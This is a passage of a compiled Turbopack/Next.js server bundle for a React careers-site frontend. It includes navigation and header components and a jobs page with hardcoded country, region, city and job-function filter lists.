                                    }, ("TURBOPACK compile-time value", void 0))
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                lineNumber: 52,
                                columnNumber: 11
                            }, ("TURBOPACK compile-time value", void 0)),
                            "English",
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                className: "w-3 h-3 transition-transform group-hover:translate-x-0.5",
                                fill: "none",
                                stroke: "currentColor",
                                viewBox: "0 0 24 24",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    strokeWidth: 2,
                                    d: "M9 5l7 7-7 7"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                    lineNumber: 58,
                                    columnNumber: 13
                                }, ("TURBOPACK compile-time value", void 0))
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                lineNumber: 57,
                                columnNumber: 11
                            }, ("TURBOPACK compile-time value", void 0))
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 51,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                        className: "px-6 py-2.5 border font-[lvl] font-semibold border-black rounded-full text-sm hover:bg-black hover:text-white transition-all duration-300",
                        children: "See all jobs"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 63,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0))
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                lineNumber: 49,
                columnNumber: 7
            }, ("TURBOPACK compile-time value", void 0)),
            menuOpen && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "lg:hidden fixed inset-0 bg-white z-50 top-16 overflow-y-auto",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("nav", {
                    className: "flex flex-col p-6 gap-6",
                    children: [
                        menuItems.map((item)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                onClick: ()=>{
                                    setActive(item.label);
                                    setMenuOpen(false);
                                },
                                className: `text-left text-xl font-light transition-colors duration-200 ${active === item.label ? 'text-black' : 'text-gray-700'}`,
                                children: item.label
                            }, item.label, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                lineNumber: 74,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0))),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                            className: "flex items-center gap-2 text-sm font-light mt-4",
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                    className: "w-4 h-4",
                                    fill: "none",
                                    stroke: "currentColor",
                                    viewBox: "0 0 24 24",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("circle", {
                                            cx: "12",
                                            cy: "12",
                                            r: "10",
                                            strokeWidth: "1.5"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 90,
                                            columnNumber: 17
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            strokeLinecap: "round",
                                            strokeLinejoin: "round",
                                            strokeWidth: "1.5",
                                            d: "M2 12h20M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 91,
                                            columnNumber: 17
                                        }, ("TURBOPACK compile-time value", void 0))
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                    lineNumber: 89,
                                    columnNumber: 15
                                }, ("TURBOPACK compile-time value", void 0)),
                                "English"
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                            lineNumber: 88,
                            columnNumber: 13
                        }, ("TURBOPACK compile-time value", void 0))
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                    lineNumber: 72,
                    columnNumber: 11
                }, ("TURBOPACK compile-time value", void 0))
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                lineNumber: 71,
                columnNumber: 9
            }, ("TURBOPACK compile-time value", void 0))
        ]
    }, void 0, true, {
        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
        lineNumber: 15,
        columnNumber: 5
    }, ("TURBOPACK compile-time value", void 0));
};
const __TURBOPACK__default__export__ = LouisVuittonNavbar;
}),
"[project]/Desktop/addidas - frontend/components/frriSpecific/LogoHeader.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>Header
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$frriSpecific$2f$FerrariNavigation$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js [ssr] (ecmascript)");
;
;
;
function Header() {
    const [isMobileMenuOpen, setIsMobileMenuOpen] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [isDesktopMenuOpen, setIsDesktopMenuOpen] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [isMobile, setIsMobile] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        // Set initial value
        const checkMobile = ()=>setIsMobile(window.innerWidth < 768);
        checkMobile(); // Call on mount
        // Add window resize listener
        window.addEventListener("resize", checkMobile);
        return ()=>window.removeEventListener("resize", checkMobile);
    }, []);
    const toggleMenu = ()=>{
        if (isMobile) {
            setIsMobileMenuOpen(!isMobileMenuOpen);
            setIsDesktopMenuOpen(false); // Ensure desktop menu is closed on mobile toggle
        } else {
            setIsDesktopMenuOpen(!isDesktopMenuOpen);
            setIsMobileMenuOpen(false); // Ensure mobile menu is closed on desktop toggle
        }
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["Fragment"], {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$frriSpecific$2f$FerrariNavigation$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
            isMobile: isMobile,
            toggleMenu: toggleMenu
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/LogoHeader.js",
            lineNumber: 31,
            columnNumber: 7
        }, this)
    }, void 0, false);
}
}),
"[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
;
const LouisVuittonJobsPage = (props)=>{
    const [active, setActive] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [menuOpen, setMenuOpen] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [heroPlaying, setHeroPlaying] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const heroVideoRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    // Refs for all video sections
    const video2Ref = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const video3Ref = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const video4Ref = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const video5Ref = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const section4Ref = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const [video2Playing, setVideo2Playing] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const [video3Playing, setVideo3Playing] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const [video4Playing, setVideo4Playing] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const [video5Playing, setVideo5Playing] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const [showFormSection, setShowFormSection] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [showCountryModal, setShowCountryModal] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [showJobModal, setShowJobModal] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [showContractModal, setShowContractModal] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [searchQuery, setSearchQuery] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [expandedSection, setExpandedSection] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("city");
    const [selectedCountries, setSelectedCountries] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    const [selectedRegions, setSelectedRegions] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    const [selectedCities, setSelectedCities] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    const [selectedJobs, setSelectedJobs] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    const [selectedContracts, setSelectedContracts] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    const menuItems = [
        {
            label: "La Maison"
        },
        {
            label: "Work Culture"
        },
        {
            label: "Sustainability"
        },
        {
            label: "News"
        }
    ];
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const videos = [
            heroVideoRef,
            video2Ref,
            video3Ref,
            video4Ref,
            video5Ref
        ];
        videos.forEach((ref)=>{
            if (ref.current) {
                ref.current.play().catch(()=>{});
            }
        });
    }, []);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (showCountryModal || showJobModal || showContractModal) {
            document.body.style.overflow = 'hidden';
        } else {
            document.body.style.overflow = 'unset';
        }
        return ()=>{
            document.body.style.overflow = 'unset';
        };
    }, [
        showCountryModal,
        showJobModal,
        showContractModal
    ]);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (showCountryModal || showJobModal || showContractModal) {
            document.body.style.overflow = 'hidden';
        } else {
            document.body.style.overflow = 'unset';
        }
        return ()=>{
            document.body.style.overflow = 'unset';
        };
    }, [
        showCountryModal,
        showJobModal,
        showContractModal
    ]);
    const toggleVideoPlay = (videoRef, setPlaying)=>{
        if (videoRef.current) {
            if (videoRef.current.paused) {
                videoRef.current.play();
                setPlaying(true);
            } else {
                videoRef.current.pause();
                setPlaying(false);
            }
        }
    };
    const handleApplyClick = ()=>{
        setShowFormSection(true);
        setTimeout(()=>{
            section4Ref.current?.scrollIntoView({
                behavior: 'smooth',
                block: 'center'
            });
        }, 100);
    };
    const countries = [
        {
            name: "France",
            count: 144
        },
        {
            name: "United States",
            count: 120
        },
        {
            name: "Italy",
            count: 40
        },
        {
            name: "South Korea",
            count: 27
        },
        {
            name: "Spain",
            count: 19
        },
        {
            name: "United Arab Emirates",
            count: 13
        },
        {
            name: "Belgium",
            count: 12
        },
        {
            name: "Australia",
            count: 11
        },
        {
            name: "Austria",
            count: 10
        },
        {
            name: "Canada",
            count: 10
        },
        {
            name: "Japan",
            count: 10
        },
        {
            name: "Taiwan Region",
            count: 8
        },
        {
            name: "Hong Kong SAR",
            count: 7
        },
        {
            name: "Macau SAR",
            count: 7
        },
        {
            name: "Switzerland",
            count: 6
        },
        {
            name: "Singapore",
            count: 4
        },
        {
            name: "Germany",
            count: 4
        },
        {
            name: "Netherlands",
            count: 4
        },
        {
            name: "Malaysia",
            count: 3
        },
        {
            name: "New Zealand",
            count: 3
        },
        {
            name: "United Kingdom",
            count: 3
        },
        {
            name: "Luxembourg",
            count: 2
        },
        {
            name: "Mexico",
            count: 2
        },
        {
            name: "Finland",
            count: 2
        },
        {
            name: "Poland",
            count: 2
        },
        {
            name: "Denmark",
            count: 1
        },
        {
            name: "Hungary",
            count: 1
        },
        {
            name: "India",
            count: 1
        },
        {
            name: "Indonesia",
            count: 1
        },
        {
            name: "Ireland",
            count: 1
        },
        {
            name: "Norway",
            count: 1
        },
        {
            name: "Panama",
            count: 1
        },
        {
            name: "Portugal",
            count: 1
        },
        {
            name: "Puerto Rico",
            count: 1
        },
        {
            name: "Romania",
            count: 1
        },
        {
            name: "South Africa",
            count: 1
        },
        {
            name: "Thailand",
            count: 1
        },
        {
            name: "Vietnam",
            count: 1
        }
    ];
    const regions = [
        {
            name: "Ile-de-France, France",
            count: 83
        },
        {
            name: "California, United States",
            count: 32
        },
        {
            name: "Auvergne-Rhône-Alpes, France",
            count: 28
        },
        {
            name: "Seoul, South Korea",
            count: 26
        },
        {
            name: "New York, United States",
            count: 17
        },
        {
            name: "Lombardia, Italy",
            count: 15
        },
        {
            name: "Centre-Val de Loire, France",
            count: 14
        },
        {
            name: "Dubai, United Arab Emirates",
            count: 13
        },
        {
            name: "Hawaii, United States",
            count: 12
        },
        {
            name: "Normandy, France",
            count: 10
        },
        {
            name: "Barcelona, Spain",
            count: 9
        },
        {
            name: "Brussels, Belgium",
            count: 9
        },
        {
            name: "Madrid, Spain",
            count: 8
        },
        {
            name: "Veneto, Italy",
            count: 8
        },
        {
            name: "Florida, United States",
            count: 7
        },
        {
            name: "Macau SAR, Macau SAR",
            count: 7
        },
        {
            name: "Tôkyô, Japan",
            count: 7
        },
        {
            name: "Vienna, Austria",
            count: 7
        },
        {
            name: "Hong Kong Island, Hong Kong SAR",
            count: 6
        },
        {
            name: "Lazio, Italy",
            count: 6
        },
        {
            name: "New South Wales, Australia",
            count: 6
        },
        {
            name: "Pays de la Loire, France",
            count: 6
        },
        {
            name: "Texas, United States",
            count: 6
        },
        {
            name: "Virginia, United States",
            count: 6
        },
        {
            name: "Campania, Italy",
            count: 5
        },
        {
            name: "Geneva, Switzerland",
            count: 5
        },
        {
            name: "Georgia, United States",
            count: 5
        },
        {
            name: "Ontario, Canada",
            count: 5
        },
        {
            name: "Taipei, Taiwan Region",
            count: 5
        },
        {
            name: "Washington, United States",
            count: 5
        },
        {
            name: "Colorado, United States",
            count: 4
        },
        {
            name: "Oregon, United States",
            count: 4
        }
    ];
    const cities = [
        {
            name: "Paris, Ile-de-France, France",
            count: 72
        },
        {
            name: "Seoul (DOM), Busan, South Korea",
            count: 22
        },
        {
            name: "New York, New York, United States",
            count: 16
        },
        {
            name: "Dubai, Dubai, United Arab Emirates",
            count: 13
        },
        {
            name: "Marsaz, Auvergne-Rhône-Alpes, France",
            count: 11
        },
        {
            name: "Milan, Sicily, Italy",
            count: 11
        },
        {
            name: "Vendôme, Centre-Val de Loire, France",
            count: 11
        },
        {
            name: "Brussels, Brussels, Belgium",
            count: 9
        },
        {
            name: "Ducey, Normandy, France",
            count: 9
        },
        {
            name: "Sarras, Auvergne-Rhône-Alpes, France",
            count: 9
        },
        {
            name: "Tokyo, Aiti, Japan",
            count: 9
        },
        {
            name: "Madrid, Málaga, Spain",
            count: 8
        },
        {
            name: "Venice, Veneto, Italy",
            count: 8
        },
        {
            name: "Asnieres Sur Seine, Ile-de-France, France",
            count: 7
        },
        {
            name: "Hong Kong SAR, Kowloon, Hong Kong SAR",
            count: 7
        },
        {
            name: "Honolulu, Hawaii, United States",
            count: 7
        },
        {
            name: "Macau SAR, Macau SAR, Macau SAR",
            count: 7
        },
        {
            name: "Vienna, Vienna, Austria",
            count: 7
        },
        {
            name: "Barbera Del Valles, Barcelona, Spain",
            count: 6
        },
        {
            name: "Costa Mesa, California, United States",
            count: 6
        },
        {
            name: "Mclean, Virginia, United States",
            count: 6
        },
        {
            name: "Rome, Lazio, Italy",
            count: 6
        },
        {
            name: "Sydney, New South Wales, Australia",
            count: 6
        },
        {
            name: "Atlanta, Georgia, United States",
            count: 5
        },
        {
            name: "Sainte Florence, Pays de la Loire, France",
            count: 5
        },
        {
            name: "Taipei, Taipei, Taiwan Region",
            count: 5
        },
        {
            name: "Toronto, Ontario, Canada",
            count: 5
        },
        {
            name: "Campllong, Girona, Spain",
            count: 4
        },
        {
            name: "Geneve, Geneva, Switzerland",
            count: 4
        },
        {
            name: "Malissard, Auvergne-Rhône-Alpes, France",
            count: 4
        },
        {
            name: "Milano Malpensa, Lombardia, Italy",
            count: 4
        },
        {
            name: "Napoli, Campania, Italy",
            count: 4
        },
        {
            name: "Portland, Oregon, United States",
            count: 4
        },
        {
            name: "San Francisco, California, United States",
            count: 4
        },
        {
            name: "Seoul, Seoul, South Korea",
            count: 4
        },
        {
            name: "Singapore, Singapore, Singapore",
            count: 4
        },
        {
            name: "St Pourcain Sur Sioule, Auvergne-Rhône-Alpes, France",
            count: 4
        },
        {
            name: "Amsterdam, Noord-Holland, Netherlands",
            count: 3
        },
        {
            name: "Beverly Hills, California, United States",
            count: 3
        },
        {
            name: "Cergy, Ile-de-France, France",
            count: 3
        },
        {
            name: "Denver, Colorado, United States",
            count: 3
        },
        {
            name: "Irving, Texas, United States",
            count: 3
        },
        {
            name: "Issoudun, Centre-Val de Loire, France",
            count: 3
        },
        {
            name: "Kuala Lumpur, Kuala Lumpur, Malaysia",
            count: 3
        },
        {
            name: "London, London, United Kingdom",
            count: 3
        },
        {
            name: "Munich, Bavaria, Germany",
            count: 3
        },
        {
            name: "Nashville, Tennessee, United States",
            count: 3
        },
        {
            name: "Newport Beach, California, United States",
            count: 3
        },
        {
            name: "Piscataway, New Jersey, United States",
            count: 3
        },
        {
            name: "Salzburg, Salisbury, Austria",
            count: 3
        },
        {
            name: "San Diego, California, United States",
            count: 3
        },
        {
            name: "San Jose, California, United States",
            count: 3
        },
        {
            name: "Seattle, Washington, United States",
            count: 3
        },
        {
            name: "Wailea, Hawaii, United States",
            count: 3
        },
        {
            name: "Antwerp, West Flanders, Belgium",
            count: 2
        },
        {
            name: "Bellevue, Washington, United States",
            count: 2
        },
        {
            name: "Dallas, Texas, United States",
            count: 2
        },
        {
            name: "Edina, Minnesota, United States",
            count: 2
        },
        {
            name: "Edmonton, Alberta, Canada",
            count: 2
        },
        {
            name: "Florence, Sicily, Italy",
            count: 2
        },
        {
            name: "Helsinki, Etelä-Suomen lääni, Finland",
            count: 2
        },
        {
            name: "Kaohsiung, Kaohsiung, Taiwan",
            count: 2
        },
        {
            name: "Lahaina, Hawaii, United States",
            count: 2
        },
        {
            name: "Luxembourg, Luxembourg, Luxembourg",
            count: 2
        },
        {
            name: "Miami, Florida, United States",
            count: 2
        },
        {
            name: "Palo Alto, California, United States",
            count: 2
        },
        {
            name: "Queenstown, Otago, New Zealand",
            count: 2
        },
        {
            name: "Roissy, Provence-Alpes-Côte-d'Azur, France",
            count: 2
        },
        {
            name: "Santa Clara, California, United States",
            count: 2
        },
        {
            name: "Scottsdale, Arizona, United States",
            count: 2
        },
        {
            name: "Troy, Michigan, United States",
            count: 2
        },
        {
            name: "Vancouver, British Columbia, Canada",
            count: 2
        },
        {
            name: "Warsaw, Mazowieckie, Poland",
            count: 2
        },
        {
            name: "Aichi, Aiti, Japan",
            count: 1
        },
        {
            name: "Alvarado, Texas, United States",
            count: 1
        },
        {
            name: "Aspen, Colorado, United States",
            count: 1
        },
        {
            name: "Auckland, Auckland, New Zealand",
            count: 1
        },
        {
            name: "Aventura, Florida, United States",
            count: 1
        },
        {
            name: "Bangalore, Karnataka, India",
            count: 1
        },
        {
            name: "Bangkok, Bangkok, Thailand",
            count: 1
        },
        {
            name: "Beaulieu sur Layon, Pays de la Loire, France",
            count: 1
        },
        {
            name: "Birmingham (USA), Alabama, United States",
            count: 1
        },
        {
            name: "Brisbane, Queensland, Australia",
            count: 1
        },
        {
            name: "Budapest, Budapest, Hungary",
            count: 1
        },
        {
            name: "Busan (DOM), Seoul, South Korea",
            count: 1
        },
        {
            name: "Cancun, Quintana Roo, Mexico",
            count: 1
        },
        {
            name: "Canoga Park, California, United States",
            count: 1
        },
        {
            name: "Chadstone, Victoria, Australia",
            count: 1
        },
        {
            name: "Charleston, South Carolina, United States",
            count: 1
        },
        {
            name: "Charlotte, North Carolina, United States",
            count: 1
        },
        {
            name: "Chicago, Illinois, United States",
            count: 1
        },
        {
            name: "Civitanova Marche, Marche, Italy",
            count: 1
        },
        {
            name: "Cleveland, Ohio, United States",
            count: 1
        },
        {
            name: "Columbus, Ohio, United States",
            count: 1
        },
        {
            name: "Copenhagen, Bornholm, Denmark",
            count: 1
        },
        {
            name: "Coral Gables, Florida, United States",
            count: 1
        },
        {
            name: "Dusseldorf, North Rhine-Westphalia, Germany",
            count: 1
        },
        {
            name: "East Hampton, New York, United States",
            count: 1
        },
        {
            name: "Figline Valdarno, Tuscany, Italy",
            count: 1
        },
        {
            name: "Forte Dei Marmi, Tuscany, Italy",
            count: 1
        },
        {
            name: "Glendale, California, United States",
            count: 1
        },
        {
            name: "Ho Chi Minh City, Ho Chi Minh City, Vietnam",
            count: 1
        },
        {
            name: "Jakarta, DKI Jakarta, Indonesia",
            count: 1
        },
        {
            name: "Johannesburg, Gauteng, South Africa",
            count: 1
        },
        {
            name: "Juilley, Normandy, France",
            count: 1
        },
        {
            name: "King Of Prussia, Pennsylvania, United States",
            count: 1
        },
        {
            name: "Knokke, West Flanders, Belgium",
            count: 1
        },
        {
            name: "Las Vegas, Nevada, United States",
            count: 1
        },
        {
            name: "Lausanne, Vaud, Switzerland",
            count: 1
        },
        {
            name: "Lille, Hauts-de-France, France",
            count: 1
        },
        {
            name: "Lisbon, Lisboa, Portugal",
            count: 1
        },
        {
            name: "Marbella, Madrid, Spain",
            count: 1
        },
        {
            name: "Marseille, Provence-Alpes-Côte-d'Azur, France",
            count: 1
        },
        {
            name: "Melbourne, Victoria, Australia",
            count: 1
        },
        {
            name: "Meyrin, Geneva, Switzerland",
            count: 1
        },
        {
            name: "Monterrey, Nuevo Leon, Mexico",
            count: 1
        },
        {
            name: "Montreal, Quebec, Canada",
            count: 1
        },
        {
            name: "Ontario, California, United States",
            count: 1
        },
        {
            name: "Orlando, Florida, United States",
            count: 1
        },
        {
            name: "Oslo, Oslo, Norway",
            count: 1
        },
        {
            name: "Palm Beach Gardens, Florida, United States",
            count: 1
        },
        {
            name: "Panama City, Panama City, Panama",
            count: 1
        },
        {
            name: "Perth, Victoria, Australia",
            count: 1
        },
        {
            name: "Roseville, California, United States",
            count: 1
        },
        {
            name: "Rotterdam, Zuid-Holland, Netherlands",
            count: 1
        },
        {
            name: "Sacramento, California, United States",
            count: 1
        },
        {
            name: "Saint Louis, Missouri, United States",
            count: 1
        },
        {
            name: "San Dimas, California, United States",
            count: 1
        },
        {
            name: "San Juan, Caribbean, Puerto Rico",
            count: 1
        },
        {
            name: "Sibiu, Sibiu, Romania",
            count: 1
        },
        {
            name: "Surfers Paradise, Queensland, Australia",
            count: 1
        },
        {
            name: "Taichung, Taichung, Taiwan Region",
            count: 1
        },
        {
            name: "Tainan, Tainan, Taiwan Region",
            count: 1
        },
        {
            name: "Tampa, Florida, United States",
            count: 1
        },
        {
            name: "Turin, Piemonte, Italy",
            count: 1
        },
        {
            name: "Verona, Campania, Italy",
            count: 1
        },
        {
            name: "Washington D.C., District of Columbia, United States",
            count: 1
        },
        {
            name: "Dublin, Dublin, Ireland",
            count: 1
        }
    ];
    const jobFunctions = [
        {
            name: "Retail",
            count: 256
        },
        {
            name: "Manufacturing",
            count: 71
        },
        {
            name: "Supply Chain & Logistics",
            count: 38
        },
        {
            name: "Finance",
            count: 18
        },
        {
            name: "Human Resources",
            count: 18
        },
        {
            name: "Marketing",
            count: 16
        },
        {
            name: "Merchandising",
            count: 15
        },
        {
            name: "Design & Creation",
            count: 13
        },
        {
            name: "Communication & Events",
            count: 12
        },
        {
            name: "Omnichannel & Data",
            count: 11
        },
        {
            name: "Tech",
            count: 5
        },
        {
            name: "Hospitality and Food & Beverage",
            count: 4
        },
        {
            name: "Purchasing",
            count: 4
